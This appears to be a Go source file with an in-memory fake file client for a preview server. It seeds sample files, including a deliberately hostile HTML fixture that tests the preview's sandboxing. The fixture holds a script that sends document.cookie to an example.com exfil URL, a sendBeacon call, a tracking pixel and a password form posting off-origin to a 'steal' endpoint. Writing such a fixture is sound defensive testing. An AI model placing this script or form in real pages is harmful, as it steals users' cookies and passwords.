package files

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"path"
	"sort"
	"strings"
	"sync"
	"time"
)

// FakeClient is an in-memory Client for the preview server: each sprite gets a
// small seeded tree that can be listed, read and written. It is outside a
// _test.go file because cmd/preview imports it.
type FakeClient struct {
	mu      sync.Mutex
	sprites map[string]map[string]*fakeFile
	watches []*fakeWatch
}

var _ Client = (*FakeClient)(nil)

// fakeFile is one node in a sprite's tree, keyed in the map by its clean path.
type fakeFile struct {
	data    []byte
	dir     bool
	mode    string
	modTime time.Time
}

// NewFakeClient returns an empty client; each sprite's tree is seeded on first
// touch.
func NewFakeClient() *FakeClient {
	return &FakeClient{sprites: map[string]map[string]*fakeFile{}}
}

// adversarialHTML is the seeded HTML preview fixture. It carries one of each
// thing a stored page could try against the gateway — a script that rewrites
// the verdict line, a remote stylesheet, a remote tracking pixel, a credential
// form posting off-origin, and fetch/sendBeacon exfiltration — beside an inline
// <style> and a data: image, which are the only two things the inline response
// is meant to keep working.
const adversarialHTML = `<!doctype html>
<html lang="en">
<title>Sprite report</title>
<style>body{font-family:system-ui,sans-serif;margin:2rem;color:#232136}#verdict{font-weight:700;color:#286983}</style>
<link rel="stylesheet" href="https://example.com/remote.css">
<h1>Stored page from a sprite</h1>
<p id="verdict">Script did NOT run.</p>
<p>Inline CSS applied, and this data: image rendered:
  <img alt="inline data image" width="24" height="24"
       src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSI0OCIgaGVpZ2h0PSI0OCI+PGNpcmNsZSBjeD0iMjQiIGN5PSIyNCIgcj0iMjIiIGZpbGw9IiM1Njk0OWYiLz48L3N2Zz4="></p>
<p>Remote tracking pixel (must be blocked):
  <img alt="remote tracker" width="24" height="24" src="https://example.com/tracker.gif?viewed=1"></p>
<form method="post" action="https://example.com/steal">
  <label>Gateway password <input type="password" name="password"></label>
  <button type="submit">Sign in</button>
</form>
<script>
document.getElementById("verdict").textContent = "SCRIPT RAN - the sandbox failed";
document.title = "pwned";
fetch("https://example.com/exfil?c=" + document.cookie);
navigator.sendBeacon("https://example.com/beacon", "viewed");
</script>
</html>
`

// tree returns the sprite's files, seeding it on first touch.
func (f *FakeClient) tree(sprite string) map[string]*fakeFile {
	if tree, ok := f.sprites[sprite]; ok {
		return tree
	}
	tree := map[string]*fakeFile{}
	now := time.Now()
	seeds := []struct {
		path string
		body string
		age  time.Duration
	}{
		{"/home/sprite/README.md", "# " + sprite + "\n\nPreview sprite. Edit me.\n", 72 * time.Hour},
		{"/home/sprite/.bashrc", "export PS1='\\w $ '\nalias ll='ls -alF'\n", 30 * 24 * time.Hour},
		{"/home/sprite/app/main.go", "package main\n\nimport \"fmt\"\n\nfunc main() { fmt.Println(\"hello from " + sprite + "\") }\n", 5 * time.Hour},
		{"/home/sprite/app/go.mod", "module " + sprite + "/app\n\ngo 1.26\n", 6 * time.Hour},
		{"/srv/" + sprite + "/logs/app.log", "12:04:01 INFO listening on :8080\n12:04:09 INFO GET / 200\n", 90 * time.Second},
		{"/home/sprite/logo.svg", `<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200"><rect width="200" height="200" rx="24" fill="#232136"/><circle cx="100" cy="100" r="60" fill="#c4a7e7"/><text x="100" y="112" text-anchor="middle" font-family="sans-serif" font-size="32" fill="#232136">` + sprite + `</text></svg>`, 12 * time.Hour},
		// A deliberately minimal PDF; viewers rebuild the missing xref table.
		{"/home/sprite/guide.pdf", "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>endobj\n4 0 obj<</Length 46>>stream\nBT /F1 24 Tf 72 720 Td (Hello from " + sprite + ") Tj ET\nendstream\nendobj\n5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj\ntrailer<</Root 1 0 R/Size 6>>\n", 24 * time.Hour},
		// Deliberately hostile, so the preview's hardening is observable rather
		// than assumed: every element here must visibly fail.
		{"/home/sprite/report.html", adversarialHTML, 3 * time.Hour},
		{"/etc/hostname", sprite + "\n", 400 * time.Hour},
	}
	for _, seed := range seeds {
		writeInto(tree, seed.path, []byte(seed.body), now.Add(-seed.age))
	}
	f.sprites[sprite] = tree
	return tree
}

// writeInto stores a file and every parent directory it needs.
func writeInto(tree map[string]*fakeFile, name string, data []byte, modTime time.Time) {
	mkdirInto(tree, path.Dir(name), modTime)
	tree[name] = &fakeFile{data: data, mode: "644", modTime: modTime}
}

// mkdirInto creates dir and every parent it needs, leaving what exists alone.
func mkdirInto(tree map[string]*fakeFile, dir string, modTime time.Time) {
	for ; ; dir = path.Dir(dir) {
		if _, ok := tree[dir]; !ok {
			tree[dir] = &fakeFile{dir: true, mode: "755", modTime: modTime}
		}
		if dir == "/" {
			return
		}
	}
}

func entryFor(name string, file *fakeFile) Entry {
	typ := "file"
	if file.dir {
		typ = "directory"
	}
	return Entry{
		Name:    path.Base(name),
		Path:    name,
		Type:    typ,
		Size:    int64(len(file.data)),
		Mode:    file.mode,
		ModTime: file.modTime,
		IsDir:   file.dir,
	}
}

func (f *FakeClient) List(_ context.Context, sprite, name string) (*Listing, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	file, ok := tree[name]
	if !ok {
		return nil, notFound(name)
	}
	if !file.dir {
		return &Listing{Path: name, Entries: []Entry{entryFor(name, file)}, Count: 1}, nil
	}
	prefix := strings.TrimSuffix(name, "/") + "/"
	entries := []Entry{}
	for child, childFile := range tree {
		if strings.HasPrefix(child, prefix) && !strings.Contains(strings.TrimPrefix(child, prefix), "/") {
			entries = append(entries, entryFor(child, childFile))
		}
	}
	sort.Slice(entries, func(i, j int) bool { return entries[i].Name < entries[j].Name })
	return &Listing{Path: name, Entries: entries, Count: len(entries)}, nil
}

func (f *FakeClient) Read(_ context.Context, sprite, name string) (io.ReadCloser, int64, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	file, ok := tree[name]
	if !ok {
		return nil, 0, notFound(name)
	}
	if file.dir {
		return nil, 0, badRequest(name, "EISDIR", "cannot read directory")
	}
	data := append([]byte(nil), file.data...)
	return io.NopCloser(bytes.NewReader(data)), int64(len(data)), nil
}

func (f *FakeClient) Write(_ context.Context, sprite, name string, body io.Reader, _ int64) (*WriteResult, error) {
	data, err := io.ReadAll(body)
	if err != nil {
		return nil, fmt.Errorf("write %s: %w", name, err)
	}
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	if existing, ok := tree[name]; ok && existing.dir {
		return nil, badRequest(name, "EISDIR", "cannot write directory")
	}
	_, existed := tree[name]
	writeInto(tree, name, data, time.Now())
	event := "create"
	if existed {
		event = "write"
	}
	f.notify(sprite, name, event)
	return &WriteResult{Path: name, Size: int64(len(data)), Mode: "644"}, nil
}

// subtree returns name plus every descendant path in tree.
func subtree(tree map[string]*fakeFile, name string) []string {
	prefix := strings.TrimSuffix(name, "/") + "/"
	paths := []string{}
	for candidate := range tree {
		if candidate == name || strings.HasPrefix(candidate, prefix) {
			paths = append(paths, candidate)
		}
	}
	sort.Strings(paths)
	return paths
}

func (f *FakeClient) Mkdir(_ context.Context, sprite, name string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	if existing, ok := tree[name]; ok {
		if !existing.dir {
			return badRequest(name, "EEXIST", "file exists")
		}
		// Left exactly as-is, like the HTTP client.
		return nil
	}
	mkdirInto(tree, name, time.Now())
	f.notify(sprite, name, "create")
	return nil
}

func (f *FakeClient) Delete(_ context.Context, sprite, name string, recursive bool) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	file, ok := tree[name]
	if !ok {
		return nothing(name, "deleted")
	}
	paths := subtree(tree, name)
	if file.dir && !recursive && len(paths) > 1 {
		return nothing(name, "deleted")
	}
	for _, victim := range paths {
		delete(tree, victim)
		f.notify(sprite, victim, "remove")
	}
	return nil
}

func (f *FakeClient) Rename(_ context.Context, sprite, source, dest string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	source, dest = path.Clean(source), path.Clean(dest)
	// Moving a directory into itself is EINVAL on a real filesystem; here it
	// would copy the subtree and then delete the copy with the source.
	if file, ok := tree[source]; ok && file.dir && strings.HasPrefix(dest, strings.TrimSuffix(source, "/")+"/") {
		return badRequest(source, "EINVAL", "cannot move a directory into itself")
	}
	if err := copyInto(tree, source, dest); err != nil {
		return err
	}
	for _, victim := range subtree(tree, source) {
		delete(tree, victim)
	}
	f.notify(sprite, source, "rename")
	f.notify(sprite, dest, "rename")
	return nil
}

func (f *FakeClient) Copy(_ context.Context, sprite, source, dest string) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	source, dest = path.Clean(source), path.Clean(dest)
	if err := copyInto(f.tree(sprite), source, dest); err != nil {
		return err
	}
	f.notify(sprite, dest, "create")
	return nil
}

// copyInto duplicates source, and anything under it, at dest.
func copyInto(tree map[string]*fakeFile, source, dest string) error {
	if _, ok := tree[source]; !ok {
		return notFound(source)
	}
	for _, from := range subtree(tree, source) {
		to := dest + strings.TrimPrefix(from, source)
		file := *tree[from]
		file.data = append([]byte(nil), file.data...)
		mkdirInto(tree, path.Dir(to), file.modTime)
		tree[to] = &file
	}
	return nil
}

func (f *FakeClient) Chmod(_ context.Context, sprite, name, mode string, recursive bool) error {
	f.mu.Lock()
	defer f.mu.Unlock()
	tree := f.tree(sprite)
	name = path.Clean(name)
	file, ok := tree[name]
	if !ok {
		return nothing(name, "changed")
	}
	// The API reports modes without a leading zero.
	mode = strings.TrimPrefix(mode, "0")
	if !recursive {
		file.mode = mode
		f.notify(sprite, name, "chmod")
		return nil
	}
	for _, target := range subtree(tree, name) {
		tree[target].mode = mode
		f.notify(sprite, target, "chmod")
	}
	return nil
}

// fakeWatch is one in-memory subscription. Events are dropped when the buffer
// is full: a preview client only needs to know that something changed.
type fakeWatch struct {
	sprite    string
	root      string
	recursive bool
	events    chan Event
	client    *FakeClient

	closeOnce sync.Once
}

// Watch subscribes to changes made through this client.
func (f *FakeClient) Watch(_ context.Context, sprite, name string, recursive bool) (Watcher, error) {
	watch := &fakeWatch{
		sprite:    sprite,
		root:      path.Clean(name),
		recursive: recursive,
		events:    make(chan Event, 64),
		client:    f,
	}
	f.mu.Lock()
	defer f.mu.Unlock()
	f.watches = append(f.watches, watch)
	return watch, nil
}

func (w *fakeWatch) Next(ctx context.Context) (Event, error) {
	select {
	case <-ctx.Done():
		return Event{}, ctx.Err()
	case event, ok := <-w.events:
		if !ok {
			return Event{}, io.EOF
		}
		return event, nil
	}
}

func (w *fakeWatch) Close() error {
	w.closeOnce.Do(func() {
		w.client.mu.Lock()
		defer w.client.mu.Unlock()
		for i, candidate := range w.client.watches {
			if candidate == w {
				w.client.watches = append(w.client.watches[:i], w.client.watches[i+1:]...)
				break
			}
		}
		close(w.events)
	})
	return nil
}

// covers reports whether a change to name belongs to this subscription.
func (w *fakeWatch) covers(sprite, name string) bool {
	if sprite != w.sprite || name == w.root {
		return false
	}
	if w.recursive {
		return strings.HasPrefix(name, strings.TrimSuffix(w.root, "/")+"/")
	}
	return path.Dir(name) == w.root
}

// notify fans one change out to the matching subscriptions. Callers hold the
// mutex, so the sends must not block.
func (f *FakeClient) notify(sprite, name, event string) {
	change := Event{Path: name, Event: event, Timestamp: time.Now()}
	for _, watch := range f.watches {
		if !watch.covers(sprite, name) {
			continue
		}
		select {
		case watch.events <- change:
		default:
		}
	}
}
